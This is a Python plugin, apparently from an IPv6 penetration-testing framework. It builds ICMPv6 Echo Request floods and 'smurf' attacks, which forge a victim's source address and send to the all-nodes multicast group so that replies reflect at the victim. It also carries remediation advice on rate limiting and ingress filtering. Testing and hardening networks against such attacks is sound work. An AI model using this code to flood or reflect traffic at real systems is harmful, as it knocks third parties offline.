"""ICMPv6 Echo flood / smurf (survey 2.8).

Root cause: ICMPv6 Echo Request (type 128) is answered by any reachable host. Two abuses:
  * a direct flood of echo requests at a victim (bandwidth / CPU exhaustion), and
  * "smurf": an echo request to a multicast group (e.g. all-nodes ff02::1) with the
    source spoofed to a victim, so every responder's Echo Reply is aimed at the victim -
    a reflection/amplification primitive. RFC 4443 Sec 4.2 actually says a node SHOULD
    send an Echo Reply to a multicast/anycast Echo Request, which is precisely why smurf
    works; the fix is to rate-limit and to refuse to answer multicast echoes anyway.
Flood volume is controlled by --count / --rate (use --count 0 for continuous).
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class EchoFlood(AttackPlugin):
    id = "icmpv6-echo-flood"
    name = "ICMPv6 Echo flood / smurf"
    category = "icmpv6"
    aliases = ("echo-flood", "smurf", "ping-flood")
    description = (
        "Flood a target with ICMPv6 Echo Requests, or smurf a multicast group with a "
        "spoofed source so every reply reflects at the victim."
    )
    survey_ref = "2.8"
    rfc_refs = ("RFC 4443 Sec 4.1", "RFC 4443 Sec 2.4")
    efficacy = (
        "Volumetric: impact scales with bandwidth, and it only reflects/amplifies where "
        "multicast Echo is answered and source filtering is absent; ICMPv6 rate limits and "
        "ingress filtering blunt it."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("smurf", "reflect off a multicast group instead of a direct flood",
                         is_flag=True, default=False),
            PluginOption("group", "multicast group to reflect off (smurf mode)",
                         default=wire.ALL_NODES),
            PluginOption("spoof-src", "source address to forge (the victim, in smurf mode)",
                         default=None),
            PluginOption("size", "echo payload bytes", default=56, type=int),
            PluginOption("dst-mac", "explicit dst MAC for a unicast target", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        size = max(0, int(ctx.opt("size", 56)))
        payload = b"\x00" * size

        if ctx.opt("smurf"):
            dst = ctx.opt("group") or wire.ALL_NODES
            src = ctx.opt("spoof-src") or ctx.target_host(ctx.src_ip)
        else:
            dst = ctx.target_host("2001:db8:aaaa::1")
            src = ctx.opt("spoof-src") or ctx.src_ip

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src, dst=dst) / ICMPv6EchoRequest(data=payload)]

    def remediation(self) -> str:
        return (
            "Rate-limit ICMPv6 (RFC 4443 Sec 2.4); do not answer echo requests sent to a "
            "multicast destination; apply BCP 38 / RFC 2827 ingress filtering against spoofing."
        )
